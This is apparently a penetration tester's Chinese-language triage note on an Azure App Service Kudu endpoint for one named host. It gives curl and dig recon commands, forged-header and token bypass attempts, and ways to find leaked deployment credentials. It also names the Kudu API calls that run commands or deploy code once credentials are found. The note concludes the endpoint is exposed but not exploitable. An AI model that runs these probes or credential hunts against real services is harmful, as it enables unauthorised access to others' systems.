## 判型命令（无凭据、只读）

```bash
# 1) 实例存在性（*.scm 非全通配，NXDOMAIN 可作对照）
dig +short mgcs.scm.azurewebsites.net A
# -> waws-prod-bn1-005.vip.azurewebsites.windows.net -> 23.101.147.117

# 2) 匿名：应 302 到 login.microsoftonline.com（client_id=abfa0a7c-...，resource=https://appservice.azure.com，site_id=<n>）
curl -sS -D - -o /dev/null https://mgcs.scm.azurewebsites.net/api/settings

# 3) Basic：错误凭据应 401 + WWW-Authenticate: Basic realm="site"
curl -sS -D - -o /dev/null -u 'dummyuser:dummypass' https://mgcs.scm.azurewebsites.net/api/settings

# 4) 批量匿名端点矩阵（全部应 302，出现 200 才是异常）
for p in / /api/ping /api/health /msdeploy.axd /api/hooks /api/dump /api/sourcecontrol \
  /api/zip /api/zipdeploy /api/wardeploy /api/siteextensions /api/webjobs /api/functions \
  /api/files /api/diagnostics /api/logs /api/stream /api/trace /api/command /api/processes \
  /api/environment /api/settings /api/vfs /api/deployments /api/publish /api/scm /api/status \
  /api/version /api/warmup; do
  printf '%-22s ' "$p"; curl -sS -m 15 -o /dev/null -w '%{http_code} %{size_download}\n' "https://mgcs.scm.azurewebsites.net$p"
done

# 5) 认证绕过测试（均应失败）
curl -sS -o /dev/null -w '%{http_code}\n' -H "X-MS-CLIENT-PRINCIPAL: $(printf '%s' '{"auth_typ":"aad","claims":[]}' | base64 -w0)" https://mgcs.scm.azurewebsites.net/api/settings   # 302，头不被信任
curl -sS -o /dev/null -w '%{http_code}\n' -H 'Authorization: Bearer abc.def.ghi' https://mgcs.scm.azurewebsites.net/api/settings                                      # 403
GIT_TERMINAL_PROMPT=0 git ls-remote https://mgcs.scm.azurewebsites.net/mgcs.git                                                                                     # 要求用户名
```

## 结论口径

- **不能**把 "scm 子域公网可达 + 401 Basic" 直接当 RCE/未授权。Basic 通道开 ≠ 可打穿，必须拿到 publish profile。
- 部署凭据为 `$appname` + 40 位随机串，在线爆破不可行（且 Azure 对失败有速率限制）；应从泄露渠道获取：
  - 公开仓库/CI 日志中的 `.publishsettings` / `*.PublishSettings` / `deploy.cmd`；
  - 主站 `/.git/`、`/deploy.cmd`、`/Properties/PublishProfiles/`、`/App_Data/` 等残留；
  - FTP（同一凭据）：`ftp://app\$app`，banner `220 Microsoft FTP Service`，错误统一 `530 User cannot log in`（无 oracle）。
- 一旦拿到：`POST /api/command {"command":"whoami","dir":"site\\wwwroot"}`；`GET /api/vfs/site/wwwroot/`；`GET /api/settings`；`/api/zipdeploy`。
- 负向证据模式：29 端点全 302 + 16 组凭据全 401 + 伪造头仍 302 + FTP 全 530 + 部署产物全 404 → 判定"暴露但不可利用"。
- 同主机旁路：主站 `/Account/Login` 对语法合法邮箱的口令提交在 ~32s 后 TLS EOF（抗自动化），在线喷洒不可行——别在同一出口重复压测。